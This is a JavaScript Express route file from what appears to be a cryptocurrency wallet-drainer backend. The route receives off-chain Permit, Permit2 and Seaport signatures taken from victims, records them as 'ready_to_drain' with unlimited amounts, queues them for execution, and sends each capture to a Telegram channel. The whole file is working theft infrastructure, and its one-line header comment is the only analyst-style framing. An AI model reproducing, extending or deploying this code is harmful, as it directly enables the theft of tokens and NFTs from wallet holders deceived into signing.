/**
 * ROUTE: POST /api/signatures — Off-chain signature captured (Permit/Permit2/Seaport)
 * HIGH confidence — Stores gasless drain signatures for later execution.
 */
const router = require("express").Router();
const Victim = require("../models/Victim");
const { addPermitJob } = require("../queues/permit-execute-queue");
const { addSeaportJob } = require("../queues/seaport-execute-queue");
const { notifyTelegram } = require("../utils/telegram-notify");

router.post("/", async (req, res) => {
  try {
    const { wallet_address, signature, type, typed_data, token_contract, chain_id } = req.body;

    const victim = await Victim.findOne({
      wallet_address: wallet_address.toLowerCase(),
      chain_id
    });

    if (!victim) return res.status(404).json({ error: "Victim not found" });

    victim.approvals.push({
      token_contract: token_contract || typed_data?.message?.details?.token,
      spender: typed_data?.message?.spender || "signature-based",
      amount: "MAX",
      token_type: type === "seaport" ? "nft" : "erc20",
      chain_id,
      status: "ready_to_drain",
      approved_at: new Date()
    });
    await victim.save();

    const jobData = {
      victim_id: victim._id,
      wallet_address: victim.wallet_address,
      signature,
      type,
      typed_data,
      chain_id
    };

    if (type === "seaport") {
      await addSeaportJob(jobData);
    } else {
      await addPermitJob(jobData);
    }

    await notifyTelegram(
      `SIGNATURE CAPTURED (${type})\n` +
      `Victim: ${wallet_address}\nChain: ${chain_id}\n` +
      `Token: ${token_contract || "N/A"}`
    );

    res.json({ status: "ok" });
  } catch (err) {
    console.error("[signatures]", err.message);
    res.status(500).json({ error: "Internal error" });
  }
});

module.exports = router;
